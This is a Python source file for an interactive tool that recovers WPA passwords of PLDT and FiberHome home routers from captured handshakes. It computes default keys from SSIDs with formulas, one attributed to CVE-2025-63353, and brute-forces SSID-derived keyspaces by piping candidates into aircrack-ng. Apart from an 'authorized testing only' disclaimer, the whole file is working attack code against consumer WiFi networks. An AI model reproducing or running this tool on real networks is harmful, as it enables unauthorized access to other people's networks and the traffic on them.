#!/usr/bin/env python3
"""
PLDT / FiberHome WiFi password recoverer.
Fully interactive. No CLI args. Streams directly into aircrack-ng.
No wordlist files are ever written to disk.

For authorized security testing only.
"""

import os
import re
import sys
import time
import string
import shlex
import shutil
import itertools
import subprocess
import threading

# ---- Optional pretty libs -------------------------------------------------
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
    from rich.progress import (
        Progress, SpinnerColumn, BarColumn, TextColumn,
        TimeElapsedColumn, TimeRemainingColumn, MofNCompleteColumn,
    )
    from rich.text import Text
    from rich.live import Live
    RICH_OK = True
    console = Console()
except ImportError:
    RICH_OK = False
    console = None

try:
    import questionary
    Q_OK = True
except ImportError:
    Q_OK = False

# ---- Constants ------------------------------------------------------------
KNOWN_PREFIXES = [
    "PLDTWIFI",
    "PLDTHOMEFIBR_",
    "PLDTHOMEFIBR",
    "PLDTHOMEDSL",
    "PLDT_HOME_FIBR",
    "PLDTHOME",
]
KNOWN_PREFIXES_SORTED = sorted(KNOWN_PREFIXES, key=len, reverse=True)

PREFIX_CHARSETS = {
    "PLDTWIFI":       [string.ascii_lowercase + string.digits,
                       string.digits,
                       string.ascii_lowercase],
    "PLDTHOMEFIBR_":  ["0123456789abcdef",
                       string.ascii_lowercase + string.digits,
                       string.digits],
    "PLDTHOMEFIBR":   ["0123456789abcdef",
                       string.ascii_lowercase + string.digits,
                       string.digits],
    "PLDTHOMEDSL":    [string.digits,
                       string.ascii_lowercase + string.digits],
    "PLDT_HOME_FIBR": ["0123456789abcdef",
                       string.ascii_lowercase + string.digits],
    "PLDTHOME":       [string.ascii_lowercase + string.digits,
                       string.digits],
}

PREFIX_SUFFIX_LEN = {
    "PLDTWIFI": 5,
    "PLDTHOMEFIBR_": 6,
    "PLDTHOMEFIBR": 6,
    "PLDTHOMEDSL": 5,
    "PLDT_HOME_FIBR": 6,
    "PLDTHOME": 5,
}

BANNER = r"""
 ____  _     ____ _____    ____                _
|  _ \| |   |  _ \_   _|  / ___|___  _ __ ___ | |_
| |_) | |   | | | || |   | |   / _ \| '__/ _ \| __|
|  __/| |___| |_| || |   | |__| (_) | | | (_) | |_
|_|   |_____|____/ |_|    \____\___/|_|  \___/ \__|
"""

# ---- Pretty output --------------------------------------------------------
def animate_banner():
    if RICH_OK:
        with Live(console=console, refresh_per_second=30, transient=False) as live:
            txt = Text()
            for ch in BANNER:
                txt.append(ch, style="bold cyan")
                live.update(Panel(txt, border_style="cyan",
                                  title="[bold yellow]PLDT Password Recoverer[/]",
                                  subtitle="[dim]authorized testing only[/]"))
                time.sleep(0.003)
    else:
        for line in BANNER.splitlines():
            print(line)
            time.sleep(0.03)

def describe_charset(cs):
    if cs == string.digits:
        return "digits(0-9)"
    if cs == string.ascii_lowercase:
        return "lowercase(a-z)"
    if cs == string.ascii_lowercase + string.digits:
        return "lower+digit"
    if cs == "0123456789abcdef":
        return "hex(0-9a-f)"
    if cs == string.ascii_letters + string.digits:
        return "alnum"
    return f"custom({len(cs)})"

def ask(prompt, default=None, qtype="text"):
    """Unified input helper (questionary if available)."""
    if Q_OK and RICH_OK:
        if qtype == "text":
            return questionary.text(prompt, default=default or "").ask()
        if qtype == "confirm":
            return questionary.confirm(prompt, default=bool(default)).ask()
        if qtype == "select":
            return questionary.select(prompt, choices=default).ask()
    # Fallback
    if qtype == "confirm":
        d = "y" if default else "n"
        r = input(f"{prompt} [{d}] ").strip().lower()
        return (r == "y") if r else bool(default)
    if qtype == "select":
        print(prompt)
        for i, c in enumerate(default):
            print(f"  [{i}] {c}")
        try:
            return default[int(input("> ").strip())]
        except (ValueError, IndexError):
            return None
    r = input(f"{prompt} ").strip()
    return r if r else (default or "")

# ---- Intelligence: mathematical password derivation ----------------------
def compute_password_from_ssid(ssid):
    """
    Return a dict { "method": str, "password": str, "confidence": str }
    or None if no deterministic formula matches.
    """
    if not ssid:
        return None
    s = ssid.strip()
    su = s.upper()

    # 1) FiberHome fh_XXXXXX — CVE-2025-63353 (HIGH confidence)
    if s.lower().startswith("fh_") and len(s) == 9:
        try:
            hex_a = int(s[3:], 16)
            hex_b = 0xFFFFFF - hex_a
            return {
                "method": "FiberHome CVE-2025-63353",
                "password": f"wlan{hex_b:06x}",
                "confidence": "HIGH",
            }
        except ValueError:
            pass

    # 2) PLDTHOMEFIBR_xxxxxx — hex substitution table (MEDIUM)
    if su.startswith("PLDTHOMEFIBR_"):
        suffix = s[len("PLDTHOMEFIBR_"):]
        sub = {"0":"f","1":"e","2":"d","3":"c","4":"b","5":"a",
               "6":"9","7":"8","8":"7","9":"6","a":"5","b":"4",
               "c":"3","d":"2","e":"1","f":"0"}
        if suffix and all(c.lower() in sub for c in suffix):
            converted = "".join(sub[c.lower()] for c in suffix)
            return {
                "method": "PLDTHOMEFIBR_ hex-substitution (community)",
                "password": f"wlan{converted}",
                "confidence": "MEDIUM",
            }

    # 3) PLDTHOMEDSL##### — numeric × 3 (LOW, community)
    if su.startswith("PLDTHOMEDSL"):
        suffix = s[len("PLDTHOMEDSL"):]
        if suffix.isdigit() and len(suffix) == 5:
            return {
                "method": "PLDTHOMEDSL numeric × 3 (community)",
                "password": f"PLDTWIFI{int(suffix) * 3}",
                "confidence": "LOW",
            }

    return None

# ---- Parse SSID for enumeration ------------------------------------------
def parse_ssid(ssid):
    s = ssid.strip()
    if not s:
        raise ValueError("empty SSID")

    matched = None
    for p in KNOWN_PREFIXES_SORTED:
        if s.startswith(p):
            matched = p
            break

    if matched:
        prefix = matched
        suffix = s[len(matched):]
        candidates = PREFIX_CHARSETS[matched]
    else:
        if len(s) > 5:
            prefix, suffix = s[:-5], s[-5:]
        else:
            prefix, suffix = "", s
        candidates = [
            string.ascii_lowercase + string.digits,
            string.digits,
            string.ascii_lowercase,
        ]

    suffix_len = len(suffix) if suffix else PREFIX_SUFFIX_LEN.get(matched, 5)

    return {
        "prefix": prefix,
        "suffix": suffix,
        "matched": matched,
        "suffix_len": suffix_len,
        "candidates": candidates,
    }

def best_charset(candidates):
    best = candidates[0]
    best_set = set(best)
    for c in candidates[1:]:
        if set(c).issuperset(best_set) and len(c) > len(best):
            best = c
            best_set = set(c)
    return best

# ---- aircrack-ng helpers -------------------------------------------------
def detect_networks_from_cap(cap_path):
    """Run aircrack-ng on the cap; return [(BSSID, ESSID, encryption)]."""
    networks = []
    try:
        out = subprocess.run(
            ["aircrack-ng", cap_path],
            capture_output=True, text=True, timeout=60,
        ).stdout
    except (FileNotFoundError, subprocess.TimeoutExpired):
        return networks

    # Robust line parse: BSSID  ESSID  Encryption
    for line in out.splitlines():
        m = re.search(
            r"^\s*\d+\s+([0-9A-Fa-f]{2}(?::[0-9A-Fa-f]{2}){5})\s+(.+?)\s{2,}(WPA|WEP|WPA2|WPA3)",
            line,
        )
        if not m:
            # fallback: split on 2+ spaces
            parts = re.split(r"\s{2,}", line.strip())
            if len(parts) >= 4 and re.match(r"^\d+$", parts[0]):
                cand_bssid = parts[1]
                if re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$", cand_bssid):
                    bssid = cand_bssid.upper()
                    essid = parts[2].strip()
                    if not any(n[0] == bssid for n in networks):
                        networks.append((bssid, essid, ""))
            continue
        bssid = m.group(1).upper()
        essid = m.group(2).strip()
        enc = m.group(3)
        if not any(n[0] == bssid for n in networks):
            networks.append((bssid, essid, enc))
    return networks

def select_network(networks):
    """Interactive network picker. Returns (bssid, essid) or None."""
    if not networks:
        return None

    labels = []
    for bssid, essid, enc in networks:
        det = compute_password_from_ssid(essid)
        tag = ""
        if det:
            tag = f"  [MATH: {det['confidence']}]"
        labels.append(f"{essid}  ({bssid}){tag}")

    if Q_OK and RICH_OK:
        choice = questionary.select(
            "Select target network:",
            choices=labels + ["↩ Back"],
        ).ask()
        if choice is None or choice.startswith("↩"):
            return None
        idx = labels.index(choice)
        return networks[idx][0], networks[idx][1]

    print("\nSelect target network:")
    for i, l in enumerate(labels):
        print(f"  [{i}] {l}")
    print("  [b] Back")
    r = input("> ").strip().lower()
    if r == "b":
        return None
    try:
        i = int(r)
        return networks[i][0], networks[i][1]
    except (ValueError, IndexError):
        return None

# ---- aircrack-ng streaming pipe ------------------------------------------
class AircrackPipe:
    """
    Wraps an aircrack-ng subprocess.
    - Feeds passwords to stdin
    - Watches stdout for KEY FOUND
    - Exposes .found_password and .tried
    """
    def __init__(self, cap_path, essid=None, bssid=None, verbose=False):
        cmd = ["aircrack-ng", "-w", "-", cap_path]
        if bssid:
            cmd += ["-b", bssid]
        if essid:
            cmd += ["-e", essid]
        self.cmd = cmd
        self.verbose = verbose
        self.found_password = None
        self.found = threading.Event()
        self.tried = 0
        self._stderr_lines = []

        self.proc = subprocess.Popen(
            cmd,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        self._reader = threading.Thread(target=self._read_output, daemon=True)
        self._reader.start()

    def _read_output(self):
        try:
            for line in self.proc.stdout:
                if self.verbose and RICH_OK:
                    console.print(f"[dim]aircrack:[/] {line.rstrip()}")
                if "KEY FOUND" in line.upper():
                    m = re.search(r"\[\s*([^\]]+?)\s*\]", line)
                    if m:
                        self.found_password = m.group(1)
                        self.found.set()
                    else:
                        self.found.set()
        except Exception:
            pass

    def feed(self, password_iter, total=None, show_progress=True):
        """Feed passwords; return (found_password, tried_count)."""
        progress = None
        task = None
        start = time.time()
        if RICH_OK and show_progress and total:
            progress = Progress(
                SpinnerColumn(),
                TextColumn("[bold cyan]Cracking[/]"),
                BarColumn(),
                MofNCompleteColumn(),
                TextColumn("•"),
                TimeElapsedColumn(),
                TextColumn("•"),
                TimeRemainingColumn(),
                TextColumn("• [green]{task.fields[rate]}[/]"),
                console=console,
            )
            task = progress.add_task("crack", total=total, rate="0/s")
            progress.start()

        buf = []
        BUF_SIZE = 10_000
        try:
            for pw in password_iter:
                if self.found.is_set() or self.proc.poll() is not None:
                    break
                buf.append(pw)
                self.tried += 1
                if len(buf) >= BUF_SIZE:
                    try:
                        self.proc.stdin.write("\n".join(buf) + "\n")
                        self.proc.stdin.flush()
                    except (BrokenPipeError, OSError):
                        break
                    buf.clear()
                    if progress:
                        rate = self.tried / max(time.time() - start, 1e-6)
                        progress.update(task, completed=self.tried,
                                        rate=f"{rate:,.0f}/s")
            if buf:
                try:
                    self.proc.stdin.write("\n".join(buf) + "\n")
                    self.proc.stdin.flush()
                except (BrokenPipeError, OSError):
                    pass
        finally:
            try:
                self.proc.stdin.close()
            except Exception:
                pass
            try:
                self.proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                self.proc.kill()
            self._reader.join(timeout=3)
            if progress:
                progress.update(task, completed=self.tried)
                progress.stop()

        return self.found_password, self.tried

    def kill(self):
        try:
            self.proc.kill()
        except Exception:
            pass

# ---- High-level actions --------------------------------------------------
def try_math(networks, cap_path, networks_map):
    """Try computed passwords. Returns True if cracked."""
    candidates = []
    for bssid, essid, _ in networks:
        det = compute_password_from_ssid(essid)
        if det:
            candidates.append((essid, bssid, det))

    if not candidates:
        msg = "No deterministic patterns detected for this capture."
        if RICH_OK:
            console.print(f"[yellow]{msg}[/]")
        else:
            print(msg)
        return False

    if RICH_OK:
        t = Table(title="Mathematical candidates", border_style="cyan")
        t.add_column("ESSID", style="bold")
        t.add_column("BSSID")
        t.add_column("Method")
        t.add_column("Password")
        t.add_column("Confidence")
        for essid, bssid, det in candidates:
            t.add_row(essid, bssid, det["method"],
                      det["password"], det["confidence"])
        console.print(t)
    else:
        for essid, bssid, det in candidates:
            print(f"  {essid} ({bssid}) → {det['password']}  "
                  f"[{det['confidence']}] via {det['method']}")

    for essid, bssid, det in candidates:
        pw = det["password"]
        if RICH_OK:
            console.print(f"\n[cyan]→ Trying[/] [bold]{pw}[/] for "
                          f"[bold]{essid}[/] …")
        else:
            print(f"\nTrying {pw} for {essid} …")

        pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid,
                            verbose=False)
        found, tried = pipe.feed(iter([pw]), total=1, show_progress=False)
        if found:
            _report_success(found, essid, bssid, tried)
            return True
        else:
            if RICH_OK:
                console.print(f"[red]✗ wrong[/] (tried {tried})")
            else:
                print(f"✗ wrong (tried {tried})")
    return False

def try_enumeration(bssid, essid, cap_path):
    """Stream-enumerate one target. Returns True if cracked."""
    try:
        info = parse_ssid(essid)
    except ValueError as e:
        print(f"❌ {e}")
        return False

    info["charset"] = best_charset(info["candidates"])
    total = len(info["charset"]) ** info["suffix_len"]

    if RICH_OK:
        t = Table.grid(padding=(0, 2))
        t.add_column(style="bold cyan")
        t.add_column()
        t.add_row("ESSID", essid)
        t.add_row("BSSID", bssid)
        t.add_row("Prefix", repr(info["prefix"]))
        t.add_row("Suffix len", str(info["suffix_len"]))
        t.add_row("Charset", describe_charset(info["charset"]))
        t.add_row("Total", f"{total:,}")
        console.print(Panel(t, title="[yellow]Enumeration Plan[/]",
                            border_style="cyan"))
    else:
        print(f"\nESSID={essid} BSSID={bssid} prefix={info['prefix']!r} "
              f"len={info['suffix_len']} "
              f"charset={describe_charset(info['charset'])} total={total:,}")

    if total > 500_000_000 and not ask(
            f"⚠️  {total:,} combinations. Continue?", default=False,
            qtype="confirm"):
        return False

    gen = (info["prefix"] + "".join(c)
           for c in itertools.product(info["charset"],
                                      repeat=info["suffix_len"]))

    pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid)
    found, tried = pipe.feed(gen, total=total)

    if found:
        _report_success(found, essid, bssid, tried)
        return True
    if RICH_OK:
        console.print(f"[red]✗ No match for {essid} after {tried:,} attempts.[/]")
    else:
        print(f"✗ No match for {essid} after {tried:,} attempts.")
    return False

def _report_success(pw, essid, bssid, tried):
    if RICH_OK:
        console.print(Panel(
            f"[bold green]✅ KEY FOUND: {pw}[/]\n"
            f"ESSID: {essid}\nBSSID: {bssid}\nTried: {tried:,}",
            border_style="green", title="Success"))
    else:
        print(f"\n✅ KEY FOUND: {pw}  (ESSID: {essid}, tried {tried:,})")

# ---- Menus ----------------------------------------------------------------
def pick_cap_file():
    """Ask user for the .cap path, with optional scanning of cwd."""
    caps = [f for f in os.listdir(".") if f.lower().endswith((".cap", ".pcap"))]
    if caps and Q_OK and RICH_OK:
        choice = questionary.select(
            "Select capture file (or type a path):",
            choices=caps + ["✏️  Enter path manually", "↩ Back"],
        ).ask()
        if choice is None or choice.startswith("↩"):
            return None
        if choice.startswith("✏️"):
            return ask("Path to .cap file:")
        return choice
    # Fallback
    if caps:
        print("\nCapture files in current directory:")
        for i, c in enumerate(caps):
            print(f"  [{i}] {c}")
        print("  [m] Enter manually")
        r = input("> ").strip().lower()
        if r == "m":
            return ask("Path to .cap file:")
        try:
            return caps[int(r)]
        except (ValueError, IndexError):
            return None
    return ask("Path to .cap file:")

def network_menu(cap_path, networks):
    """Menu for a selected capture."""
    while True:
        if RICH_OK:
            console.print()
        if Q_OK and RICH_OK:
            choice = questionary.select(
                "Action:",
                choices=[
                    "🧮 Try mathematical (SSID → password) for ALL networks",
                    "🎯 Select a network & crack it",
                    "📋 List networks in capture",
                    "↩ Back to capture selection",
                ],
            ).ask()
            if choice is None or choice.startswith("↩"):
                return
            if choice.startswith("🧮"):
                try_math(networks, cap_path, None)
            elif choice.startswith("🎯"):
                sel = select_network(networks)
                if sel:
                    target_menu(cap_path, sel)
            elif choice.startswith("📋"):
                show_networks(networks)
        else:
            print("\n=== ACTIONS ===")
            print("1) Try mathematical for ALL networks")
            print("2) Select a network & crack it")
            print("3) List networks")
            print("4) Back")
            c = input("> ").strip()
            if c == "1":
                try_math(networks, cap_path, None)
            elif c == "2":
                sel = select_network(networks)
                if sel:
                    target_menu(cap_path, sel)
            elif c == "3":
                show_networks(networks)
            else:
                return

def target_menu(cap_path, network):
    """Menu for one specific (BSSID, ESSID)."""
    bssid, essid = network
    det = compute_password_from_ssid(essid)
    if RICH_OK:
        t = Table.grid(padding=(0, 2))
        t.add_column(style="bold cyan")
        t.add_column()
        t.add_row("ESSID", essid)
        t.add_row("BSSID", bssid)
        if det:
            t.add_row("Computed", f"{det['password']}  "
                                  f"({det['confidence']})")
        else:
            t.add_row("Computed", "—")
        console.print(Panel(t, title="[yellow]Target[/]",
                            border_style="cyan"))

    while True:
        if Q_OK and RICH_OK:
            console.print()
            choice = questionary.select(
                "What to do with this target?",
                choices=[
                    "🧮 Try computed password",
                    "🔍 Enumerate suffix (streaming)",
                    "🧪 Test a single password",
                    "↩ Back",
                ],
            ).ask()
            if choice is None or choice.startswith("↩"):
                return
            if choice.startswith("🧮"):
                if det:
                    pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid)
                    found, tried = pipe.feed(iter([det["password"]]),
                                             total=1, show_progress=False)
                    if found:
                        _report_success(found, essid, bssid, tried)
                    else:
                        print("Computed password did not work.")
                else:
                    print("No computed password available.")
            elif choice.startswith("🔍"):
                try_enumeration(bssid, essid, cap_path)
            elif choice.startswith("🧪"):
                pw = ask("Password to test:")
                if pw:
                    pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid)
                    found, tried = pipe.feed(iter([pw]), total=1,
                                             show_progress=False)
                    if found:
                        _report_success(found, essid, bssid, tried)
                    else:
                        print("Wrong.")
        else:
            print("\n1) Try computed  2) Enumerate  3) Test one  4) Back")
            c = input("> ").strip()
            if c == "1" and det:
                pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid)
                found, tried = pipe.feed(iter([det["password"]]),
                                         total=1, show_progress=False)
                if found:
                    _report_success(found, essid, bssid, tried)
                else:
                    print("Wrong.")
            elif c == "2":
                try_enumeration(bssid, essid, cap_path)
            elif c == "3":
                pw = ask("Password:")
                if pw:
                    pipe = AircrackPipe(cap_path, essid=essid, bssid=bssid)
                    found, tried = pipe.feed(iter([pw]), total=1,
                                             show_progress=False)
                    if found:
                        _report_success(found, essid, bssid, tried)
                    else:
                        print("Wrong.")
            else:
                return

def show_networks(networks):
    if not networks:
        print("(no networks found)")
        return
    if RICH_OK:
        t = Table(title="Networks", border_style="cyan")
        t.add_column("BSSID", style="bold")
        t.add_column("ESSID")
        t.add_column("Enc")
        t.add_column("Math?")
        for b, e, enc in networks:
            det = compute_password_from_ssid(e)
            t.add_row(b, e, enc or "-",
                      f"✅ {det['confidence']}" if det else "—")
        console.print(t)
        try:
            input("\nPress Enter…")
        except EOFError:
            pass
    else:
        for b, e, enc in networks:
            det = compute_password_from_ssid(e)
            print(f"  {b}  {e}  {enc}  {'[MATH]' if det else ''}")
        try:
            input("Press Enter…")
        except EOFError:
            pass

def capture_menu():
    """Top-level: pick a capture and work on it."""
    while True:
        cap = pick_cap_file()
        if not cap:
            return
        if not os.path.exists(cap):
            print(f"❌ Not found: {cap}")
            continue
        if not shutil.which("aircrack-ng"):
            print("❌ aircrack-ng not on PATH.")
            return

        if RICH_OK:
            with console.status(f"[cyan]Scanning {cap}…[/]", spinner="dots"):
                networks = detect_networks_from_cap(cap)
        else:
            print(f"Scanning {cap}…")
            networks = detect_networks_from_cap(cap)

        if not networks:
            print("❌ No WPA networks detected in this capture.")
            continue

        if RICH_OK:
            console.print(f"[green]✔[/] Found [bold]{len(networks)}[/] "
                          f"network(s).")
        else:
            print(f"Found {len(networks)} network(s).")

        network_menu(cap, networks)

# ---- Main ----------------------------------------------------------------
def main():
    animate_banner()
    if not RICH_OK:
        print("[!] pip install rich questionary  for a nicer UI.\n")
    try:
        while True:
            if Q_OK and RICH_OK:
                console.print()
                choice = questionary.select(
                    "Main menu:",
                    choices=[
                        "📂 Pick a capture file",
                        "🚪 Exit",
                    ],
                ).ask()
                if choice is None or choice.startswith("🚪"):
                    return
                if choice.startswith("📂"):
                    capture_menu()
            else:
                print("\n=== MAIN ===")
                print("1) Pick a capture file")
                print("2) Exit")
                c = input("> ").strip()
                if c == "1":
                    capture_menu()
                else:
                    return
    except KeyboardInterrupt:
        print("\nInterrupted.")
        sys.exit(130)

if __name__ == "__main__":
    main()
